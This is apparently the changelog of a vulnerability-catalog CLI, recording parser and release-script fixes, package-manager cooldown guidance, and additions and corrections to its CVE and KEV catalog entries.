Error messages, warnings, help text, comments, skills and the README and AGENTS.md now use American spelling. The two `--operator` errors read "Unicode NFC normalization", the `--publisher-namespace` help reads "organization" and the `--attest-ownership` help reads "authorization". The RWEP scoring warnings read "recognized" and "unrecognized", and the library-author collector reports workflows "recognized as publish-related". The skills' output templates use the American forms, for example "RWEP-Prioritized CVE Exposure". Text that quotes or names a source keeps the source's spelling: GDPR and NIS2 quotations, the EU AI Act's "biometric categorisation system", the UK Online Safety Act's "categorised services", the titles of UK and Japanese publications and laws, and the names of organizations such as the Canadian Centre for Cyber Security. Result keys, flags, codes and skill triggers keep their spelling: `recognised` and `normalised` in the active-exploitation result, `--include-judgement-shaped`, the `RWEP_AE_UNRECOGNISED` and `RWEP_FACTOR_UNRECOGNISED` codes, and the `noisy neighbour` trigger.

The codebase-pattern gate adds a warning class, `british-spelling`. It reports British spellings in comments and string literals under `bin/`, `lib/`, `orchestrator/` and `scripts/`, and skips any word with a capital after its first letter, text inside backticks in a comment, and the term `judgement-shaped`. A line marked `// allow:british-spelling — <reason>` is skipped.

The test-count gate no longer treats a `/*` inside a line comment, a string or a regex literal as the start of a block comment, and a quote inside a regex literal such as `/it's/` no longer opens a string. A `/` after the `)` that closes an `if`, `while`, `for` or `with` head starts a regex literal, and a quote whose string reaches the end of its line unclosed is read as code, so a regex such as ``if (ok) /`/.test(s)`` cannot hide a block comment either. A block comment inside a template literal's `${...}` interpolation is stripped like any other. A comment such as `// scans lib/*.js` followed later by a string containing `*/` made it skip every test in between. It undercounted 36 tests, and the baseline now records the full count.

`scripts/release.js prepare` and `regen` now run `scripts/sync-manifest-metadata.js` and then `refresh-reverse-refs` before `sign-all`, so a skill edit that changes `forward_watch` or `description` reaches `manifest.json` before the manifest is signed. The manifest-sync test runs the sync script against a temporary copy of the manifest, skills and `lib/`. A stale manifest fails the test, and the test does not rewrite the repository's `manifest.json`.

## 0.21.24 — 2026-10-04

The 33 tests that produce or tamper with a signed attestation now run on every checkout, including CI. They used to skip when `.keys/private.pem` was absent. They now run the CLI from a temporary copy of the package in which the skills and manifest are re-signed with a key pair generated for the test run, and `keys/EXPECTED_FINGERPRINT` in the copy is pinned to that key. The tests do not read or write the repository's own `keys/` or `.keys/`. `makeCli` in `tests/_helpers/cli.js` takes a `cliPath` option that selects the CLI to run.

## 0.21.23 — 2026-10-03

The catalog adds five CVEs from CISA's Known Exploited Vulnerabilities catalog, none with public exploit code.

CVE-2026-102489 and CVE-2026-102490 are a Zammad chain that CISA added on 2026-10-02 and flags for forensic triage. CVE-2026-102489 is a session flaw in Zammad 6.3.0 through 6.5.4 that leads to remote code execution as the zammad user, and CVE-2026-102490 lets that local user escalate to root. Zammad 6.5 and older are end of support, so the entries point to Zammad 7.2.0, give the 7.x upgrade prerequisites (a PostgreSQL migration from MySQL or MariaDB, and Elasticsearch 8.15 or newer), and put DIVD's log check and evidence capture before any restart, rebuild or credential rotation. Zammad has published no fix for CVE-2026-102490, and DIVD's records disagree on whether 7.1.0 and later are affected; the entries state both positions.

CVE-2019-18187, CVE-2020-8467 and CVE-2020-8468 are Trend Micro flaws CISA added on 2021-11-03: a directory traversal in the OfficeScan 11.0 and XG server, a remote code execution in the Apex One and OfficeScan XG migration tool, and a content validation escape that lets an attacker manipulate Apex One, OfficeScan XG and Worry-Free Business Security agent components. The entries give the server and agent fixed builds separately where they differ, with each patch's prerequisites.

The catalog holds 1,764 CVEs.

## 0.21.22 — 2026-10-03

Catalog entries now carry `cisa_kev_forensic_triage`, CISA's KEV `forensicTriage` value: `true` for "Yes" and `false` for "No". The field is `null` or absent for an entry that is not KEV-listed. A `true` value means BOD 26-04 requires federal civilian agencies to complete CISA's forensics triage as part of remediation, which starts with capturing volatile data before patching. The KEV refresh fills and reconciles it like the ransomware designation, new KEV drafts carry it, and `exceptd cve <id>` (and `--json`), citation resolution and the playbook runner's matched CVEs report it. 61 of the 1,603 KEV-listed entries are flagged.

The same refresh brings in seven ransomware designations CISA has added since those entries were curated (CVE-2016-4117, CVE-2022-37969, CVE-2022-41352, CVE-2025-14733, CVE-2026-20316, CVE-2026-59310, CVE-2026-63077), and the entry text that stated the old designation now states the current one.

## 0.21.21 — 2026-10-03

Registry-cooldown guidance now names settings that take effect. The `sbom` playbook, the `supply-chain-integrity` skill and the CVE-2026-45321 remediation recommended `before=72h` or `minimumReleaseAge=4320` in `.npmrc`. npm ignores `before=72h` because `before` takes a date, and it does not read `minimumReleaseAge`, which is pnpm's setting, so neither one sets a cooldown under npm. They now recommend `min-release-age=3` in `.npmrc` for npm 11.10.0 or later, or `minimumReleaseAge: 4320` in `pnpm-workspace.yaml` for pnpm 10.16.0 or later.

The `sbom` playbook's `npm-registry-no-cooldown` indicator now asks whether each package manager the build installs with has an effective cooldown, resolved the way that manager resolves it: its configuration sources in precedence order, the default for its version, and its exclusion list. It counts only lockfiles the build installs from, not fixture, example, archived or vendored ones, and it tests whether a cooldown is in effect, not its length. A CI step that runs `yarn add` or `yarn up` with `--no-time-gate` leaves Yarn with no effective cooldown, and on Yarn 4.17 and later a `npmScopes.<scope>.npmMinimalAgeGate` value replaces the global gate for that scope, so a scope set to 0 has none. It lists the settings and the versions that read them: npm `min-release-age` from 11.10.0 and `min-release-age-exclude` from 11.17.0, pnpm `minimumReleaseAge` from 10.16.0 (pnpm 11 defaults it to 1440 minutes), and Yarn `npmMinimalAgeGate` from 4.10 (Yarn 4.12 defaults it to `1d`). A setting for another package manager, a `before=` date in the future, and a `minimumReleaseAge=` line in `.npmrc` do not count as an npm cooldown, and an exclusion entry that matches a third-party package for any version removes the cooldown for it; an entry pinned to specific versions removes it only for those versions, and counts when one of them was published inside the cooldown window. The verdict is inconclusive when the artifact cannot establish the effective value. The `npmrc-cooldown-policy` artifact now reads the global npmrc as well as the project and user files, and records the version of each package manager the build runs (a `packageManager` field alone does not establish it), its exclusion list, and any cooldown setting the CI workflow passes on the command line or in the environment. The Yarn recommendation gives `npmMinimalAgeGate: 4320` for Yarn 4.10 and 4.11, where the value is in minutes, and `npmMinimalAgeGate: 3d` for Yarn 4.12 and later. Before, a repository that set npm's key was reported as having no cooldown, and a repository that set only the pnpm key in `.npmrc` passed.

The `sbom` and `library-author` collectors now read `npm-shrinkwrap.json`. A project that locks with it alone was reported as having no lockfile, and its entries were not checked for missing integrity hashes. When both npm lockfiles are present, the collectors check both, because which one npm reads depends on the npm version that runs the install: npm 11 and earlier prefer `npm-shrinkwrap.json`, and npm 12 does not read it. The `sbom` collector reports a missing hash in either file and confirms the finding as build-consumed only when both have one; the `library-author` collector reports a verdict only when the two files agree. A lone `npm-shrinkwrap.json` gives no definitive verdict in either collector, since npm 12 does not read it. A lockfile that cannot be parsed now leaves the integrity verdict undecided instead of letting another, clean lockfile report a miss.

The repository's own `.npmrc` now sets `min-release-age=3`. Its `minimumReleaseAge=4320` line had no effect, and npm printed `Unknown project config "minimumReleaseAge"` on every command.

## 0.21.20 — 2026-10-03

`scripts/release.js watch` and `merge` now read every page of a pull request's review threads. Before, they read only the first 50, so an unresolved thread past the fiftieth was not seen, and a failed GitHub query was read as zero unresolved threads. Both phases now stop with the error instead.

The release script also stops on a failed `git` or `gh` read where an empty answer would let the phase continue: the clean-tree checks in `prepare` and `regen`, the open-PR lookup, the merge-state read, and the tag GUARD's `rev-parse`, local tag and `ls-remote` checks.

`scripts/release.js release` now waits up to twenty minutes for npm to serve the new version, and each read revalidates npm's cached package metadata (`npm view --prefer-online`). The registry can take more than ten minutes to serve a successful publish, and the phase reported a failed release when it did.

Every CI, release, CodeQL, Scorecard and ATLAS-currency job now sets `timeout-minutes` (45 for the test and release-validation jobs, 15 to 30 for the others), so a hung job stops instead of running until GitHub's six-hour limit. The daily data refresh job, which runs about three hours, keeps the six-hour limit.

## 0.21.19 — 2026-10-03

`attest list --since`, `reattest --since`, `--bundle-epoch` and `attest prune --all-older-than` now refuse a date that does not exist. Before, `2026-02-30` passed validation and was read as 2026-03-02, so `attest prune --all-older-than 2026-02-30` also removed attestations from 2026-03-01.

`ai-run` in streaming mode now decodes stdin as one UTF-8 stream. A multibyte character split across two pipe reads was decoded as U+FFFD replacement characters, which changed the evidence and its `evidence_hash`. The MITRE ATT&CK, ICS, ATLAS, D3FEND and RFC refreshers had the same defect when a response arrived in several chunks, and could write U+FFFD into `data/` catalogs.

`run --upstream-check`, `doctor --registry-check` and `node scripts/validate-vendor-online.js` stop reading a response larger than 16 MiB.

The KEV required-action restart detector, which the catalog-gap predeploy gate and `refresh --curate-batch` run over catalog text, no longer backtracks on long whitespace runs. A clause subject with 150 spaces took between one and seven seconds to check, depending on the machine; it now takes under a millisecond. The detector now reads each whitespace run in a clause subject as one space, so a line break between `live-patch` and `notes` no longer keeps it from matching.

The refresh scripts refuse a `CAP` that is not a non-negative integer, and exit 2. `CAP=5x` was read as NaN, which disabled the cap and imported every upstream entry.

`--verbose` is deprecated, and no verb reads it. Passing it now prints a note to stderr saying so; `--quiet` and `--json-stdout-only` suppress the note. Verbs that check their flags, such as `cve`, `skill` and `refresh`, still refuse it as an unknown flag.

The codebase-pattern gate adds two blocking classes. `number-env-coerce` flags `Number(process.env...)`. `stream-chunk-string-decode` flags a stream `data` handler that appends chunks to a string, unless a `setEncoding` call on that stream or a `StringDecoder` appears above it in the same block and within 60 lines.

## 0.21.18 — 2026-10-03

`exceptd framework-gap <framework> <CVE>` now prints what the catalog records for that CVE against each matching control: the catalog's statement of how the control applies to the CVE, and the zero-day lesson's covered and adequate verdict with its reason. `--json` carries them as `cve_analysis.controls`, one record per control with `control`, `framework`, `control_name`, `statement`, `covered`, `adequate` and `coverage_gap`, and `summary.cve_controls` counts them. A free-text scenario, an id the catalog does not carry, or an auto-imported draft entry reports `cve_analysis: null`. `all` lists every lesson control, including one the framework registry does not list. A narrower filter shows such a control when the filter, compared with case, spaces, hyphens and underscores ignored, is a prefix of the control's key, as `nist-800-53` is a prefix of `NIST-800-53-AC-2-7`. It also shows the control when the filter is contained in the framework name of a registry control whose key shares the most leading hyphen-separated segments with the control's key, at least two. `ISO/IEC 27001:2022` is contained in the framework name of `ISO-27001-2022-A.8.8`, which shares `ISO-27001-2022` with `ISO-27001-2022-A.5.30`. When the closest registry controls share exactly two segments, each of their framework names must contain the shortest one, so a key such as `NIST-800-171-3.14.1` is not shown under the other NIST 800 documents. The CLI accepts a filter only when it is contained in a registry framework name or starts a registry control key.

Nine lesson coverage entries recorded `adequate` as text ("reference only", "partial", "closest"). They now record `false`, and the test suite requires every covered and adequate verdict to be a boolean.

## 0.21.17 — 2026-10-02

324 Australian Essential Eight entries are corrected: 187 statements in the CVE catalog and 137 coverage records in the zero-day lessons. Many earlier statements gave the wrong patch window or maturity level for the affected product's asset class, or misstated what an Application Hardening, MFA or Backup requirement covers; each correction follows the wording of the pinned ISM release. Adobe Flash Player patch statements that give a patch window now apply ISM-1693, one month at Maturity Levels Two and Three, instead of the browser patch windows, and five Flash Player patch statements in the catalog now state that ISM-1704 requires removing it. In 26 lesson records the Essential Eight control is now marked as not covering the flaw: 8 Patch records for mobile handset and other Apple device operating systems, which are outside the Essential Eight; 6 Application Hardening records for Adobe Flash Player, for which the current user application hardening requirements name no control; and 12 Application Hardening records for devices, software or attack paths that user application hardening does not reach. 5 records are now marked as covering the flaw, and 2 are now marked as adequate for it. Four coverage records that had no gap text now have one. In the zero-day lessons, 46 control-requirement descriptions and evidence texts now match the corrected Essential Eight statements or the corrected vendor facts below, the control requirement for CVE-2024-53704 no longer lists the Essential Eight patch control, which was adequate for that flaw, and 2 prevention entries no longer name an Essential Eight control that does not cover the product. Vendor advisory records are corrected: SonicWall's advisory for CVE-2024-53704 is rated high (CVSS 8.2) rather than critical, SQLite's release notes for CVE-2025-6965 carry no severity rating, Google's Chrome release notes of 2022-08-30 rate CVE-2022-3038 Critical, and Apple's iOS 16.7.1 advisory for CVE-2023-42824 is dated 2023-10-10. CVE-2026-43500's affected versions now follow NVD (kernels from 5.3 before 6.18.29, from 6.19 before 7.0.6, and four release candidates), and its six vendor advisory records no longer carry publication dates from before the flaw's 2026-05-08 disclosure: Red Hat's advisory is dated 2026-05-11, and the other five carry no date. CVE-2023-42824's affected versions now include iOS and iPadOS 17.0 through 17.0.2, fixed in 17.0.3, and CVE-2021-30869's macOS fixes no longer list Security Update 2021-001 for Catalina or Mojave: Catalina was fixed by Security Update 2021-006 Catalina, and Mojave received no fix. CVE-2022-42856's iOS 12.5.7 backport is recorded as arriving 19 days, not six weeks, after the KEV due date. CVE-2012-0507's texts now state that disabling the Java browser plugin closes the untrusted-applet path but not the untrusted Java Web Start path, which only the update or removal of the runtime closes.

## 0.21.16 — 2026-09-29

The skill catalog-facts predeploy gate now also compares three more skill table columns with the catalog. The Active Exploitation column is compared with `active_exploitation`. A Patch column is compared with `patch_available`; its header is Patch, or Patch followed by "/" and Mitigation, Remediation or Workaround, each word singular or plural and the header optionally followed by Available or Availability. A Live Patch column is compared with `live_patch_available`; its header is Live Patch written with a space or a hyphen, optionally ending in -able or -es, and optionally followed by Available or Availability. A bare "Livepatch" header is not compared. Other patch and exploitation headers ("Patch Reboot Required?", "Patch Applied?", "Active Exploitation Actor") are not compared. Each cell is compared only in a small set of unambiguous wordings, and any other wording is not compared. An exploitation cell is compared when the whole cell is a state such as "Confirmed", "Suspected", "Unknown", "Theoretical only", "Confirmed mass exploitation" or "Confirmed exploitation 2024"; a plain none wording such as "None", "None observed" or "No exploitation observed in the wild", which agrees with a none or theoretical entry, as a Theoretical cell agrees with a none entry; or a plain denial of confirmation such as "No confirmed exploitation" or "None known", which differs only from a confirmed entry. "Confirmed PoC", "Suspected (supply-chain)" and "No confirmed mass exploitation" are not compared. A patch cell reads as a patch when the whole cell is a vendor patch, update or fix statement such as "Vendor patch", "Vendor fix released", "Vendor patch + config hardening" or "Mitigation + vendor patch", or a Yes followed by one ("Yes, vendor patch"). A bare Yes reads as a patch in a Patch column only; under a Patch / Mitigation, Remediation or Workaround header it is not compared. A Yes with any other text after it ("Yes (workaround)", "Yes, if on 2.x") is not compared. A patch cell reads as no patch when the whole cell is a denial such as "Vendor patch pending", "Vendor update not yet available", "No", "No vendor patch (EoL)" or "Mitigation only; no vendor patch". A Live Patch cell is compared when it opens with a Yes or No that ends the cell or is followed by a comma, semicolon, period, colon, dash or parenthesis ("Yes (kpatch/livepatch)"), and no qualifying word or second answer follows; "No-reboot hotpatch", "Yes (kpatch pending)" and "No (Ubuntu); Yes (RHEL kpatch)" are not compared. These three columns are compared only on a row that names a single CVE, under an identifier header or, in a table with no identifier header, in the first column, and only when no other row in the same section has that CVE as its own row CVE. A section runs from one "#" or "##" heading to the next, so "###" and deeper sub-headings ("### RHEL 9") stay in their parent section. A row's own CVE is the one its first CVE-bearing cell names alone, not counting a row whose CVE cell only points to one ("No vendor CVE; see CVE-..."); a row that names no CVE and leaves blank the cell under the row above's CVE continues that row. An identifier header is CVE or CVEs, optionally preceded by Evidence and followed by ID or Class, alone or as one "/" part of the header ("Class / CVE"), with a parenthetical note ignored ("CVE (if any)"). A header that holds a related, sibling, similar, see also, example, e.g., analog, analogue, PoC, demo, exploit, note, comment, rationale, reason, description or detail word (singular or plural), in its note or in any "/" part ("CVE (example)", "PoC / CVE"), is not an identifier header, and a first column under such a header, or under any other header that names a CVE ("CVE Number", "Paired CVE"), does not name the row. When a later cell of the row cites another CVE ("Chained with CVE-..."), when the row's only CVE is a case cited in such a column, or when the section has that CVE as the row CVE of several rows (one row, one table or one sub-heading per distribution or product line), the row's CVSS, RWEP, KEV, public-exploit and AI cells are compared and its exploitation, patch and live-patch cells are not.

## 0.21.15 — 2026-09-28

The catalog adds CVE-2026-88772, a DTLS memory overflow in Citrix NetScaler ADC and NetScaler Gateway that can lead to remote code execution or denial of service. CISA added it to KEV on 2026-09-27 with a 2026-09-30 due date and requires forensic triage; Citrix bulletin CTX697096 reports exploitation in the wild. The fixed builds are 14.1-73.37, 13.1-64.23, 14.1-73.37 FIPS and 13.1.37.279, and the upgrade reboots the appliance. The entry puts the Citrix indicator scan and the CTX694799 evidence collection before any upgrade or reboot. It records an appliance with `-dtls OFF` on every SSL VPN virtual server and no virtual server of type DTLS as mitigated with residual risk for this CVE, and states that the setting does not make it safe to defer the upgrade, because the same builds are also affected by CVE-2026-88771, whose KEV facts the entry gives. It scores RWEP 51. The catalog holds 1,759 CVEs.

## 0.21.14 — 2026-09-28

14 skills stated CVSS, RWEP, KEV, public-exploit or AI-discovery values for catalog CVEs that disagreed with the catalog, and now match it. The cloud-IAM incident skill listed runc CVE-2024-21626 and the xz backdoor CVE-2024-3094 as KEV-listed with RWEP 88 and 70; CISA has listed neither, and the catalog scores them 35 and 45. The Dirty Frag and Fragnesia CVEs (CVE-2026-43284, CVE-2026-43500, CVE-2026-46300) now read as AI-assisted discoveries with RWEP 53, 47 and 35, where several skills said they were human-discovered and scored 38, 32 and 20; a KEV listing would take Fragnesia to 60, and confirmed exploitation to 80. The security maturity tiers now place the Dirty Frag pair in the Practical tier, which covers RWEP 30 and above. The Windsurf MCP entry (CVE-2026-30615) reads CVSS 8.0 throughout, and CVE-2026-45321 reads as KEV-listed on 2026-05-27 rather than pending. The exploit-scoring factor breakdown for the Windsurf MCP entry gave its public exploit 10 points and its blast radius 20, so its rows summed to 15 against a stated RWEP of 35; they now read 20 and 30.

A new predeploy gate, `scripts/check-skill-catalog-facts.js`, compares every skill table row, prose line and parenthesized CVE list ("CVE-2026-43284 (Dirty Frag ESP/IPsec, 53, CVSS 8.8)") that states one of these values for a catalog CVE with `data/cve-catalog.json`, and fails when they disagree or when a line states a score for several CVEs outside per-CVE parentheses. It also compares each row of an RWEP factor table under a heading that names one CVE with that CVE's `rwep_factors`.

## 0.21.13 — 2026-09-28

472 catalog and zero-day lesson texts on 337 entries no longer quote raw catalog field names as prose. An evidence text that read "KEV-listed 2024-11-18 with active_exploitation confirmed, poc_available true, RWEP 82" now reads "CISA added it to its Known Exploited Vulnerabilities catalog on 2024-11-18. Active exploitation is confirmed, a proof of concept is available, and the entry carries an RWEP score of 82", and "patch_required_reboot is false" now reads "applying the fix does not require a reboot". The rewritten texts include 324 lesson evidence and control texts, 44 `live_patch_notes`, 37 `poc_description` and 15 `rwep_correction_note` fields. Four indicators on CVE-2026-31431, CVE-2026-46300 and CVE-2026-39987 now test for a version "in the affected version range listed for this entry". The RWEP factor breakdowns in `rwep_notes` still use the scoring formula's field names.

The KEV scope note on CVE-2026-45321 said the entry was correctly recorded as not KEV-listed, but CISA added CVE-2026-45321 to KEV on 2026-05-27. The discovery note on CVE-2022-22620 said its discovery source was recorded as unknown, but the entry records a human researcher. Both notes now match their entries.

## 0.21.12 — 2026-09-28

The `affected` text on 306 catalog entries and the vendor update path on 19 no longer name raw catalog fields. "Microsoft Windows — see vendor advisory linked in verification_sources for affected version ranges." now reads "Microsoft Windows. The affected version ranges are in the vendor advisory this entry links to.", and the update path reads "Apply the vendor security update per the vendor advisory this entry links to". The two TeleMessage TM SGNL entries (CVE-2025-48927 and CVE-2025-48928) link no vendor advisory, and their text now says so and names CISA's KEV entry and the NVD record as the sources. Their affected versions now read "TeleMessage TM SGNL service as operated through 2025-05-05 (per the NVD record); no version range is published", in place of "versions per vendor advisory", and their first behavioral indicator no longer refers to a fixed release named in a vendor advisory. The indicator source notes on these two entries no longer cite a vendor advisory. On CVE-2008-4250, CVE-2009-1537, CVE-2009-3459, CVE-2010-0249 and CVE-2010-0806, the first behavioral indicator and its source note now name the fixing bulletin the NVD record references (MS08-067, MS09-028, APSB09-15, MS10-002 and MS10-018) in place of a vendor advisory the entry does not record, and the note on CVE-2025-1316 names CISA ICS advisory ICSA-25-063-08 rather than an Edimax advisory. The Edimax IC-7100 entry (CVE-2025-1316) now names CISA ICS advisory ICSA-25-063-08 as the source of its affected builds, and the node-ipc entry no longer points to a verification-sources note that does not exist.

26 of these texts repeated the vendor in the product name or carried a doubled space. "SimpleHelp  SimpleHelp", "Kentico Kentico Xperience" and "Erlang Erlang/OTP" now read "SimpleHelp", "Kentico Xperience" and "Erlang/OTP".

## 0.21.11 — 2026-09-28

446 zero-day lesson texts and 7 catalog fields on 341 CVEs no longer cite the curation input. Evidence and control texts that read "Packet records cisa_kev true with kev_date 2025-10-02, poc_available true" or "the packet places the defect in ..." now state each fact in a sentence and name its source where there is one: CISA's KEV entry, the vendor advisory, or a framework gap recorded for the entry. Every quotation attributed to CISA's KEV entry matches the KEV record. The catalog gap audit's `pipeline-wording` class now reports no texts, and the predeploy budget gate holds it at 0.

The discovery note on CVE-2017-17562 said the KEV entry lists no vendor. The KEV entry names Embedthis as the vendor and links no vendor advisory, and the note now says so.

`scripts/audit-catalog-gaps.js` now lists every extended class it covers under `totals.extended` and `extended_findings`, with a count of 0 for a class that has no findings. It used to leave such a class out, so `--class pipeline-wording` returned no count at all once the class reached 0.

## 0.21.10 — 2026-09-28

626 catalog and zero-day lesson texts on 240 CVEs no longer say that CISA's KEV required action calls for a restart or reboot. CISA's required action for these CVEs says to apply mitigations per vendor instructions, follow BOD 22-01 guidance for cloud services, or discontinue use of the product. Every one of these entries records `patch_required_reboot: true`, so each text keeps the restart and drops only the attribution: "the vendor patch typically requires a service restart or system reboot per the KEV requiredAction" now ends at "system reboot". 239 of the texts are `live_patch_notes` fields in the catalog.

The catalog gap audit's `logical-consistency` class now reports a text that credits a restart or reboot to the KEV required action, and `exceptd refresh --curate-batch` refuses to apply a batch whose new entry or lesson uses the form these texts shared, "requires a service restart or system reboot per the KEV requiredAction", and lists any other phrasing the check matches under `warnings`. An accurate reference to the required action, such as "apply mitigations per the KEV requiredAction", does not match, and neither does a negated restart, such as "no service restart or system reboot is required per the KEV requiredAction".

## 0.21.9 — 2026-09-27

159 more zero-day lesson texts that cited the curation input instead of a source now state the fact directly. The `pipeline-wording` class in the catalog gap audit now also recognizes labels such as "Packet records ...", "Packet attack vector: ..." and "Packet NIST-800-53-SI-2 gap: ...", and phrases such as "the packet places ...", "a public exploit recorded in the packet", "Priority follows the packet rather than ..." and "the packet's boundary-protection gap". The class reports 326 texts, and the predeploy budget gate now holds it at 326. Network wording such as "a device forwarding the packet", "the length supplied in the packet", "the protocol version named in the packet", "the options listed in the packet header" or "the packet's inter-frame gap" does not match.

`exceptd refresh --curate-batch` now refuses a batch for curation-input wording only when a new entry or lesson cites a catalog field name after "packet", as in "Packet fields: cisa_kev true" or "the packet's live_patch_notes ...". Other curation-input wording, such as "Packet: ..." or "the packet names ...", is listed under a new `warnings` array in the output, and the batch still applies.

63 reusable-control descriptions in the zero-day lessons carried another CVE's product, CWE, fixed build or KEV listing date. Each now describes the control in general terms or the entry's own flaw. They include the Apple JavaScriptCore text on seven Adobe Flash Player, Oracle Fusion Middleware, Microsoft Silverlight and Checkbox Survey entries, the nginx 1.30.1 sentence on 17 entries for other web software, the Android 2026-06-01 patch level on eight Samsung, Android, Linux kernel, Code Aurora and Arm Mali entries, a Windows Remote Desktop Services text on CVE-2022-22047 and CVE-2026-68820, and a FortiCloud SSO text on CVE-2018-13382. Six Adobe Acrobat and Reader entries no longer name CWE-1321 or say the fix requires a restart. Two lesson texts gave a KEV listing date a few days off CISA's: CISA listed CVE-2025-14174 on 2025-12-12 and CVE-2025-24201 on 2025-03-13.

The Cisco advisory on CVE-2025-32433 is now recorded under vendor Cisco rather than Erlang.

The catalog gap audit's `logical-consistency` class now reports a catalog or lesson text that states a KEV listing date other than the entry's `cisa_kev_date`, and `exceptd refresh --curate-batch` refuses a batch when a new entry or lesson assigns a different listing date to its own CVE id, as in "CVE-2025-0108 was KEV-listed on 2026-02-10" or "CISA added CVE-2025-0108 to KEV on 2026-02-10", and lists any other mismatch, such as "The predecessor of CVE-2025-0108 was KEV-listed on ...", under `warnings`. The check ignores case, so "kev-listed" counts. KEV due dates do not match, and neither does a date that belongs to another CVE named earlier in the same sentence, such as "CVE-2011-0611, a sibling, was KEV-listed 2022-06-09" on an entry for a different CVE. A sentence that also names the entry's own CVE, or refers back to its own flaw as in "Unlike CVE-2020-0002, this flaw was KEV-listed ...", is still checked.

## 0.21.8 — 2026-09-27

1,998 zero-day lesson texts and 2 catalog fields no longer cite the curation input instead of a source, as in "Packet: ...", "Packet fields for CVE-...", "the packet's own ..." or a catalog field name such as `cisa_kev` or `live_patch_notes` quoted as evidence. Each text now states the fact directly, and names CISA's KEV entry or the vendor advisory where that is the source. The `pipeline-wording` class in the catalog gap audit falls from 2,159 texts to 159, and the predeploy budget gate now holds it at 159.

## 0.21.7 — 2026-09-27

The catalog holds 1,758 CVEs after one addition from CISA KEV: CVE-2021-1905, a use-after-free in the Qualcomm Adreno GPU driver on Android and other Snapdragon devices. It has no public exploit, and the fix needs a device restart. Google's Threat Analysis Group attributes its use as a zero-day to the commercial surveillance vendor Intellexa.

Four Qualcomm entries now include their CVE id in the title, because CISA gives them the same name: the new CVE-2021-1905 and the existing CVE-2022-22071, CVE-2023-33063 and CVE-2025-27038.

The framework gap for Australian ISM control ISM-0298 now also covers the check that an applied update carries the fix for a given vulnerability, such as an Android device whose security patch level is not one the vendor's bulletin lists the fix under. Its theater test asks for that evidence for one remediated CVE, and CVE-2021-1905 is the gap's first evidence entry.

## 0.21.6 — 2026-09-27

The catalog holds 1,757 CVEs after three additions from CISA KEV: CVE-2021-22893, an authentication bypass in Pulse Connect Secure, CVE-2021-20022, an arbitrary file upload in SonicWall Email Security, and CVE-2021-38645, a local privilege escalation in Microsoft's Open Management Infrastructure. None has a public exploit. The Pulse Connect Secure and SonicWall flaws carry CISA's ransomware designation and need a restart before the fix takes effect.

## 0.21.5 — 2026-09-27

The catalog holds 1,754 CVEs after two additions from CISA KEV, both SonicWall flaws that carry CISA's ransomware designation: CVE-2021-20021, an improper privilege management flaw in SonicWall Email Security, and CVE-2021-20016, a SQL injection in the SMA 100 series SSL VPN. Neither has a public exploit, and both need a restart before the fix takes effect.

## 0.21.4 — 2026-09-26

`exceptd refresh --curate-batch` now refuses a batch whose new catalog entries or zero-day lessons cite the curation input instead of a source, as in "Packet: ...", "Packet fields: ...", "the packet names ...", "the packet's own ..." or "per the packet", and it writes nothing when it does. It checks every submitted entry and lesson, including one marked `_auto_imported`. The catalog gap audit has a matching `pipeline-wording` class: `npm run audit-catalog-gaps -- --class pipeline-wording` lists the 2,159 existing texts with that wording (2,157 lesson texts and 2 catalog fields), and the predeploy budget gate fails if the count grows. Wording about network packets, such as "packet data", "Packet fields are not validated", "the malformed packet: its length" or "the packet socket (AF_PACKET)", and the exploit archive Packet Storm do not match.

`npm run audit-catalog-gaps -- --class` now accepts every class the gap detectors report.

## 0.21.3 — 2026-09-24

The catalog holds 1,752 CVEs after 32 additions from CISA KEV. Twenty-one are Microsoft flaws, among them two links of the ProxyShell Exchange chain (CVE-2021-31207 and CVE-2021-34473), the CryptoAPI certificate-validation spoofing flaw CVE-2020-0601, the SharePoint deserialization flaw CVE-2019-0604, and Win32k, Common Log File System and Windows Error Reporting privilege escalations. Five are Oracle WebLogic Server and Oracle Coherence flaws, two are Firefox and Thunderbird use-after-free flaws, and the rest cover Arista VeloCloud Orchestrator, Nagios XI, PlaySMS and Progress Telerik UI for ASP.NET AJAX.

Seventeen of the new entries have a public exploit, four carry CISA's ransomware designation, and 16 need a host restart before the fix takes effect.

Eighteen entries now include their CVE id in the title, because CISA names these flaws by product and defect class and the same name already covered another record. Fifteen are new entries, and three are existing ones: CVE-2017-11826, CVE-2020-14644 and CVE-2022-41082.

`exceptd refresh --curate-batch` now writes a per-CVE test that accepts an empty `cwe_refs` list, which the catalog already allows for records NVD assigns no CWE. The test fails on any value that is not a `CWE-<number>` id. The command also sets `_meta.last_updated` in `data/cve-catalog.json` and `data/zeroday-lessons.json` to the date it applies a batch, and it writes a curator-supplied advisory in the `{ vendor, id, url, published }` form with the `advisory_id`, `severity` and `published_date` fields every other advisory uses.

## 0.21.2 — 2026-09-23

`ai_discovery_source` now records who found each vulnerability, and every catalog entry and its zero-day lesson carry the same value. The affected product's own vendor or project team is `vendor_research`. An outside researcher, security company, incident responder or bug-bounty reporter, named or anonymous, is `human_researcher`, or `bug_bounty_ai_augmented` when AI tooling found the flaw. `unknown` means no source identifies who found or reported the flaw.

389 entries changed, each decided from its own discovery notes:

- 255 that credit an outside researcher or company with finding the flaw, or with reporting it or its exploitation in the wild to the vendor, moved from `vendor_research` to `human_researcher`. CVE-2020-15415, which credits the CLP-team researcher group, is one of them.
- 87 that name no finder moved from `vendor_research` to `unknown`.
- The 20 entries that had no value now have one.
- Five AI-found entries credited to an outside company's AI system moved to `bug_bounty_ai_augmented`: Horizon3, GreyNoise, CERT Polska, and Google's Big Sleep on SQLite and on FFmpeg.
- Four entries with `ai_discovered` false that carried an AI-only value now read `human_researcher`.
- 18 others were corrected from their notes, among them six whose notes credit an anonymous outside reporter, which moved from `unknown` to `human_researcher`.

668 lessons were updated to match their catalog entry, and the eight exploit-availability records whose value differed now match their catalog entry. Discovery notes that stated a value the entry does not hold were corrected.

Batch curation now records `unknown` when a judgment names no finder, instead of `vendor_research`, and fills a lesson's value from its entry. The catalog validator reports an AI-only value on an entry whose `ai_discovered` is not true, `human_researcher` on an AI-discovered entry, and a lesson whose value differs from its catalog entry. Under `--strict`, which the pre-publish gate uses, each is an error.

## 0.21.1 — 2026-09-23

The catalog holds 1,720 CVEs after four additions from CISA KEV. Three are Linux kernel flaws CISA listed on 18 September 2026: the AF_ALG crypto interface race (CVE-2025-39964), the kernel TLS receive-path flaw (CVE-2025-39682) and the ebtables SNAT out-of-bounds write (CVE-2026-53266). The fourth is the Zyxel GS1900 switch web management overflow (CVE-2026-7273), listed on 21 September.

